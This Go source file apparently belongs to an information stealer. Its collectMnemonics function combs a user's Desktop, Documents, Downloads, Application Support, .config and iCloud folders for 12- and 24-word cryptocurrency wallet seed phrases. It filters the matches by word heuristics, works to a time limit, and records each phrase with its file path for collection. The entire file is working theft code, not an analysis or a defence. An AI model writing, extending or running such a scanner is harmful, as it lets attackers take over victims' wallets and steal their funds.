package main

import (
	"os"
	"path/filepath"
	"regexp"
	"strings"
	"time"
)

var reM12 = regexp.MustCompile(`\b(?:[a-z]{3,8} ){11}[a-z]{3,8}\b`)
var reM24 = regexp.MustCompile(`\b(?:[a-z]{3,8} ){23}[a-z]{3,8}\b`)

var mnStop = map[string]bool{"the": true, "and": true, "is": true, "of": true, "to": true, "in": true, "it": true, "you": true, "that": true, "he": true, "she": true, "they": true, "we": true, "was": true, "for": true, "on": true, "with": true, "as": true, "at": true, "be": true, "this": true, "have": true, "from": true, "or": true, "had": true, "by": true, "but": true, "not": true, "what": true, "were": true, "when": true, "your": true, "can": true, "said": true, "there": true, "each": true, "which": true, "do": true, "how": true, "their": true, "if": true, "will": true, "out": true, "into": true, "than": true, "them": true, "then": true, "now": true, "only": true, "its": true, "also": true, "been": true, "who": true, "more": true, "some": true, "would": true, "make": true, "like": true, "him": true, "time": true, "has": true, "two": true, "way": true, "could": true, "my": true}

func mnOk(s string) bool {
	w := strings.Fields(s)
	if len(w) != 12 && len(w) != 24 {
		return false
	}
	bad := 0
	for _, x := range w {
		if mnStop[x] {
			bad++
		}
	}
	return bad <= 2
}

func collectMnemonics(dst string) {
	seen := map[string]bool{}
	dl := time.Now().Add(70 * time.Second)
	h := home()
	var roots []string
	for _, d := range []string{"Desktop", "Documents", "Downloads", "Library/Application Support", ".config", "Library/Mobile Documents"} {
		roots = append(roots, filepath.Join(h, filepath.FromSlash(d)))
	}
	for _, r := range roots {
		filepath.Walk(r, func(p string, i os.FileInfo, err error) error {
			if err != nil || i == nil {
				return nil
			}
			if time.Now().After(dl) {
				return filepath.SkipAll
			}
			if i.IsDir() {
				if swSkip[strings.ToLower(i.Name())] {
					return filepath.SkipDir
				}
				if strings.Count(p, string(os.PathSeparator)) > 8 {
					return filepath.SkipDir
				}
				return nil
			}
			if i.Size() == 0 || i.Size() > 256<<10 {
				return nil
			}
			switch strings.ToLower(filepath.Ext(p)) {
			case ".txt", ".json", ".csv", ".md", ".rtf", ".log", ".bak", ".dat", ".ini", "":
			default:
				return nil
			}
			b, e := os.ReadFile(p)
			if e != nil {
				return nil
			}
			low := strings.ToLower(string(b))
			emit := func(m string) {
				m = strings.TrimSpace(m)
				if m == "" || seen[m] || !mnOk(m) {
					return
				}
				seen[m] = true
				sdWrite(dst, p, "mnemonic", m)
			}
			for _, m := range reM24.FindAllString(low, 6) {
				emit(m)
			}
			for _, m := range reM12.FindAllString(low, 6) {
				emit(m)
			}
			return nil
		})
	}
	logf("mnscan done")
}
